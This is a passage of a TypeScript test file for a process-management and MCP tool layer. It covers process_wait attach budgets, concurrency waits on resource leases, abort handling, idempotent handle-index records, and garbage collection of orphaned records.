    expect(got?.isError).not.toBe(true);
    expect(
      (got?.structuredContent as { process?: { concurrencyWait?: unknown } })?.process?.concurrencyWait,
    ).toMatchObject({
      source: 'resource_lease',
      blockingProcessId: first.processId,
      blockingOwnerRelation: 'process_owner',
    });

    const waited = await callProcessTool(ctx, 'process_wait', {
      repo_id: fx.repository.repoId,
      process_id: blocked.processId,
      timeout_ms: 1_000,
    });
    expect(waited?.isError).not.toBe(true);
    expect(
      (waited?.structuredContent as { process?: { concurrencyWait?: unknown } })?.process?.concurrencyWait,
    ).toMatchObject({
      source: 'resource_lease',
      blockingProcessId: first.processId,
      blockingOwnerRelation: 'process_owner',
    });

    await waitForProcess(fx.controllerHome, fx.repository.repoId, first.processId, { timeoutMs: 10_000 });
    const next = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', `require('fs').writeFileSync(${JSON.stringify(marker)}, 'next-action')`],
        cwd: fx.repoRoot,
      },
      resourceClaims,
      timeoutMs: 10_000,
    });
    expect(next).toMatchObject({ completed: true, ok: true });
    expect(readFileSync(marker, 'utf8')).toBe('next-action');
  });

  test('process_wait keeps the default MCP attach budget short enough for shared Runtime concurrency', () => {
    expect(DEFAULT_PROCESS_WAIT_ATTACH_BUDGET_MS).toBeLessThanOrEqual(30_000);
  });

  test('process_wait returns a normal running attach result before its transport budget and later attaches to the same execution', async () => {
    const fx = fixture();
    const marker = join(fx.root, 'physical-execution-count.txt');
    const started = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: [
          '-e',
          `require('fs').appendFileSync(${JSON.stringify(marker)}, '1'); setTimeout(() => process.exit(0), 250)`,
        ],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 1,
      timeoutMs: 5_000,
    });
    const ctx = {
      controllerHome: fx.controllerHome,
      repo: fx.repoRoot,
      processWaitAttachBudgetMs: 25,
    } as unknown as MultiRepositoryMcpToolContext;
    const first = await callProcessTool(ctx, 'process_wait', {
      repo_id: fx.repository.repoId,
      process_id: started.processId,
      timeout_ms: 1_000,
    });
    expect(first?.isError).not.toBe(true);
    const firstPayload = first?.structuredContent as {
      process?: { status?: string; completed?: boolean };
      requestedWaitMs?: number;
      attachBudgetMs?: number;
    };
    expect(firstPayload.process).toMatchObject({ status: 'running', completed: false });
    expect(firstPayload).toMatchObject({ requestedWaitMs: 1_000, attachBudgetMs: 25 });

    const terminalAttachCtx = {
      ...ctx,
      processWaitAttachBudgetMs: 1_000,
    } as MultiRepositoryMcpToolContext;
    const second = await callProcessTool(terminalAttachCtx, 'process_wait', {
      repo_id: fx.repository.repoId,
      process_id: started.processId,
      timeout_ms: 2_000,
    });
    expect(second?.isError).not.toBe(true);
    const secondContent = second?.structuredContent as { process?: { completed?: boolean } } | undefined;
    expect(secondContent?.process?.completed).toBe(true);
    expect(readFileSync(marker, 'utf8')).toBe('1');
  });

  test('process_wait abort returns observation-interrupted state without cancelling durable execution', async () => {
    const fx = fixture();
    const started = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 1500)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      returnHandleImmediately: true,
    });
    const abort = new AbortController();
    const ctx = {
      controllerHome: fx.controllerHome,
      repo: fx.repoRoot,
      processWaitAttachBudgetMs: 5_000,
      signal: abort.signal,
    } as unknown as MultiRepositoryMcpToolContext;
    const waiting = callProcessTool(ctx, 'process_wait', {
      repo_id: fx.repository.repoId,
      process_id: started.processId,
      timeout_ms: 5_000,
    });
    const timer = setTimeout(() => abort.abort(), 50);
    const interrupted = await waiting;
    clearTimeout(timer);
    expect(interrupted?.isError).not.toBe(true);
    expect(interrupted?.structuredContent).toMatchObject({
      process: { processId: started.processId, status: 'running', completed: false, observationInterrupted: true },
      synchronization: 'observation_interrupted',
      reExecuted: false,
    });

    const terminal = await waitForProcess(fx.controllerHome, fx.repository.repoId, started.processId, {
      timeoutMs: 5_000,
    });
    expect(terminal).toMatchObject({ completed: true, status: 'succeeded', ok: true });
  }, 15_000);
});

describe('process handle index write amplification', () => {
  test('identical handle re-records do not advance control-plane revision', () => {
    const fx = fixture();
    const processId = 'proc_handle_idempotent';
    const target = forgeInstanceExecutionTarget(fx.controllerHome);
    const first = recordProcessHandleIndexEntry(fx.controllerHome, {
      processId,
      lane: 'lightweight',
      target,
      principalId: 'principal-a',
      commandId: 'cmd-a',
      now: '2026-11-21T00:00:00.000Z',
    });
    expect(first?.updatedAt).toBe('2026-11-21T00:00:00.000Z');
    const before = readControlPlaneRecord(fx.controllerHome, 'process_handle_index', 'instance', processId);
    expect(before?.revision).toBe(1);

    const second = recordProcessHandleIndexEntry(fx.controllerHome, {
      processId,
      lane: 'lightweight',
      target,
      principalId: 'principal-a',
      commandId: 'cmd-a',
      now: '2026-11-21T00:00:10.000Z',
    });
    expect(second?.updatedAt).toBe('2026-11-21T00:00:00.000Z');
    const after = readControlPlaneRecord(fx.controllerHome, 'process_handle_index', 'instance', processId);
    expect(after?.revision).toBe(1);
  });

  test('re-recording an identical handle strips historical non-native fields without losing the locator', () => {
    const fx = fixture();
    const processId = 'proc_handle_native_shape';
    const target = forgeInstanceExecutionTarget(fx.controllerHome);
    writeControlPlaneRecord(fx.controllerHome, {
      namespace: 'process_handle_index',
      scope: 'instance',
      key: processId,
      schemaVersion: 1,
      action: 'fixture_old_process_index',
      value: {
        schemaVersion: 1,
        processId,
        lane: 'managed',
        target,
        commandId: 'cmd-native',
        recordedAt: '2026-10-24T00:00:00.000Z',
        updatedAt: '2026-10-24T00:00:00.000Z',
        obsoleteMarker: 'no-longer-a-process-field',
      },
    });
    const before = readControlPlaneRecord(fx.controllerHome, 'process_handle_index', 'instance', processId);
    expect(before?.revision).toBe(1);
    expect(before?.value).toHaveProperty('obsoleteMarker');

    const normalized = recordProcessHandleIndexEntry(fx.controllerHome, {
      processId,
      lane: 'managed',
      target,
      commandId: 'cmd-native',
      now: '2026-11-26T00:00:00.000Z',
    });
    expect(normalized?.processId).toBe(processId);
    const after = readControlPlaneRecord(fx.controllerHome, 'process_handle_index', 'instance', processId);
    expect(after?.revision).toBe(2);
    expect(after?.value).not.toHaveProperty('obsoleteMarker');
    expect(after?.value).toMatchObject({
      processId,
      target,
      commandId: 'cmd-native',
      recordedAt: '2026-10-24T00:00:00.000Z',
      updatedAt: '2026-11-26T00:00:00.000Z',
    });
    recordProcessHandleIndexEntry(fx.controllerHome, {
      processId,
      lane: 'managed',
      target,
      commandId: 'cmd-native',
      now: '2026-11-26T00:00:01.000Z',
    });
    expect(readControlPlaneRecord(fx.controllerHome, 'process_handle_index', 'instance', processId)?.revision).toBe(2);
  });

  test('deleteProcessRecord removes the rebuildable handle locator', () => {
    const fx = fixture();
    const processId = 'proc_handle_delete_with_record';
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'succeeded',
      route: 'managed',
      command: { kind: 'argv', executable: process.execPath, args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [],
      interactiveWaitMs: 0,
      timeoutMs: 1_000,
      maxOutputBytes: 1_024,
      startedAt: '2026-11-01T00:00:00.000Z',
      updatedAt: '2026-11-01T00:00:01.000Z',
      finishedAt: '2026-11-01T00:00:01.000Z',
      terminalFenceToken: 1,
      terminalWritten: true,
      leasesReleased: true,
      leaseReleaseState: 'released',
      identity: { pid: 1, processStartTime: 'Mon Jan  1 00:00:00 2001', executableFingerprint: 'dead' },
      stdoutPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${processId}.stdout.log`),
      stderrPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${processId}.stderr.log`),
      exitReceiptPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${processId}.exit.json`),
      logPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${processId}.stdout.log`),
    });
    recordProcessHandleIndexEntry(fx.controllerHome, {
      processId,
      lane: 'managed',
      target: forgeInstanceExecutionTarget(fx.controllerHome),
    });
    expect(readProcessHandleIndexEntry(fx.controllerHome, processId)?.processId).toBe(processId);
    expect(deleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId)).toBe(true);
    expect(readProcessHandleIndexEntry(fx.controllerHome, processId)).toBeUndefined();
  });

  test('orphan handle-index GC removes stale locators without a Process record', () => {
    const fx = fixture();
    const processId = 'proc_handle_orphan_gc';
    recordProcessHandleIndexEntry(fx.controllerHome, {
      processId,
      lane: 'managed',
      target: forgeInstanceExecutionTarget(fx.controllerHome),
    });
    expect(readProcessHandleIndexEntry(fx.controllerHome, processId)?.processId).toBe(processId);
    // Negative age is the established retention test seam: every current row is eligible.
    const result = gcOrphanedProcessHandleIndexEntries(fx.controllerHome, {
      olderThanMs: -1_000,
      maxRows: 50,
    });
    expect(result.removed).toBeGreaterThanOrEqual(1);
    expect(readProcessHandleIndexEntry(fx.controllerHome, processId)).toBeUndefined();
  });
});
